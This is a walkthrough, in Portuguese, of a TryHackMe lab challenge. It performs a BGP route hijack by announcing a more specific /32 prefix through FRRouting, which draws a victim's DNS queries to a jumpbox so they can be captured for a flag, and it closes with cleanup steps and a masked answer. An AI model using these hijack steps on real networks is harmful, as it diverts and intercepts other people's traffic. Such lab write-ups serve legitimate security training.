# Operation Reroute

Sala: [Operation Reroute](https://tryhackme.com/room/operationreroute) · Challenge · Hard

A sala simula três sistemas autônomos. O destino DNS `10.10.10.10` existe em duas redes que anunciam `10.10.10.0/24`. Para fazer a consulta da vítima chegar à rede controlada no laboratório, anuncie um prefixo mais específico (`10.10.10.10/32`) no roteador do AS 1111 e encaminhe esse endereço ao jumpbox. Não é necessário iniciar AttackBox: a Kali local conectada à VPN alcança o jumpbox fornecido pela **Lab Machine**.

## 1. Mapear o caminho

Inicie apenas a Lab Machine da sala e copie o IP exibido. Acesse o jumpbox, que fica dentro da topologia simulada:

```bash
telnet MACHINE_IP 6001
```

No shell do jumpbox, confira os endereços e a rota padrão. Em seguida, entre no roteador com as credenciais mostradas na própria sala (`ttm` / `ttm2024`):

```bash
ip -brief address
ip route
ssh ttm@192.168.1.1
```

O SSH do roteador abre a CLI do FRRouting. Inspecione o AS local, o vizinho BGP e a lista que filtra anúncios de saída:

```text
show running-config
show bgp ipv4 unicast
show bgp summary
show ip prefix-list
```

O endereço da vítima DNS está no `/24` disputado. Um anúncio do mesmo tamanho não altera o caminho que a vítima usa; o prefixo `/32` prevalece pela regra de correspondência mais longa.

## 2. Anunciar a rota específica

No roteador, crie uma rota estática exata para o jumpbox (`192.168.1.100`), permita o novo prefixo no filtro de saída e o anuncie em BGP:

```text
configure
ip route 10.10.10.10/32 192.168.1.100
ip prefix-list bgp-out seq 30 permit 10.10.10.10/32
router bgp 1111
address-family ipv4 unicast
network 10.10.10.10/32
end
show bgp ipv4 unicast
show bgp ipv4 unicast neighbors 10.1.1.2 advertised-routes
```

Confirme que `10.10.10.10/32` aparece como rota válida e foi anunciado ao vizinho. O FRRouting exige uma entrada `/32` exata na tabela de rotas para ativar o comando `network`; o `/24` conectado, sozinho, não basta.

## 3. Registrar a consulta DNS

Saia do SSH para voltar ao jumpbox. Adicione ali o endereço sequestrado à interface da rede do AS 1111:

```bash
ip addr add 10.10.10.10/32 dev eth0
ip -brief address show eth0
```

Copie o [script auxiliar](scripts/operation_reroute_dns.py) para `/tmp/operation_reroute_dns.py` no jumpbox. Se estiver usando o terminal Telnet diretamente, uma forma simples é `cat > /tmp/operation_reroute_dns.py`, colar o conteúdo do script e finalizar com **Ctrl+D**. Execute:

```bash
python3 /tmp/operation_reroute_dns.py
```

O script escuta UDP/53 e imprime o IP de origem e o nome de cada consulta. Aguarde uma consulta originada de `192.168.2.100`, a vítima indicada no diagrama. O nome solicitado tem um rótulo codificado antes de `flag`; a pergunta da sala pede apenas o domínio interno ao final do nome, sem esse rótulo. Anote-o e envie na tarefa 1. Confirme **Correct Answer**.

## 4. Encerrar a alteração no laboratório

Depois da captura, pare o script com **Ctrl+C**, remova o endereço adicional no jumpbox e retire o anúncio e a rota do roteador:

```bash
ip addr del 10.10.10.10/32 dev eth0
ssh ttm@192.168.1.1
```

```text
configure
router bgp 1111
address-family ipv4 unicast
no network 10.10.10.10/32
exit-address-family
no ip prefix-list bgp-out seq 30 permit 10.10.10.10/32
no ip route 10.10.10.10/32 192.168.1.100
end
```

Encerre a Lab Machine quando a sala estiver concluída.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | After hijacking the route, DNS1 starts receiving queries from the victim. What is the internal domain name the victim is trying to resolve? | `sek...` |

## Arquivos auxiliares

| Arquivo | Finalidade |
| --- | --- |
| [operation_reroute_dns.py](scripts/operation_reroute_dns.py) | Recebe consultas UDP/53 no jumpbox, mostra o domínio solicitado e responde NXDOMAIN para evitar repetições excessivas. |
